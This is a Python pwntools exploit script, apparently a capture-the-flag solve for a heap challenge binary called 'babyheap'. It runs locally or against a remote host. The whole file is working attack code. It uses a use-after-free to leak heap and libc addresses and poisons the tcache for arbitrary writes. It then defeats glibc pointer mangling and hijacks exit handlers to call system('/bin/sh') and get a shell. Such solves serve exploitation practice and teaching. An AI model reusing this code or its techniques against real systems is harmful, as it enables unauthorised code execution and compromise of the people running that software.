from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./babyheap_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

rol = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

def encrypt(v, key):
    return p(rol(v ^ key, 0x11, 64))

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def create(idx, data):
    sla(b'> ', b'1')
    sla(b'Index? ', str(idx).encode())
    sa(b'Content? ', data)

def read(idx):
    sla(b'> ', b'2')
    sla(b'Index? ', str(idx).encode())

def upd(idx, data):
    sla(b'> ', b'3')
    sla(b'Index? ', str(idx).encode())
    sa(b'Content? ', data)

def _del(idx):
    sla(b'> ', b'4')
    sla(b'Index? ', str(idx).encode())

def aaw(addr, data, idx, _heap):
    create(idx, b'0' * 0x20)
    create(idx + 1, b'0' * 0x20)
    _del(idx)
    _del(idx + 1)
    upd(idx + 1, p(addr ^ _heap) + b'\n')
    create(idx + 2, b'0' * 0x20)
    create(idx + 3, data)

def main():
    for i in range(2):
        create(i, b'0'*0x20)
    _del(0)
    read(0)
    _heap = int.from_bytes(chall.recv(6), 'little')
    log.info(f"Heap: {hex(_heap)}")
    _del(1)
    upd(1, p(((_heap << 12) + 0x310) ^ _heap) + b'\n')
    pause()
    create(2, b'0'*0x20)
    create(3, p(0) + p(0xcf1) + b'\n')
    pause()
    sla(b'> ', b'1' * 0xd00)
    pause()
    read(3)
    chall.recv(16)
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x203b20
    log.info(f"Libc: {hex(libc.address)}")
    key = libc.address - 0x2890
    exit_funcs = libc.address + 0x204fc0
    payload = p(0) + p(1) + p(4) + encrypt(libc.sym['system'], 0) + p(next(libc.search(b'/bin/sh\x00'))) + p(0)
    aaw(key, p(0) * 2, 4, _heap)
    aaw(exit_funcs, payload, 8, _heap)
    sla(b'> ', b'a')
    check()

if __name__ == "__main__":
    main()
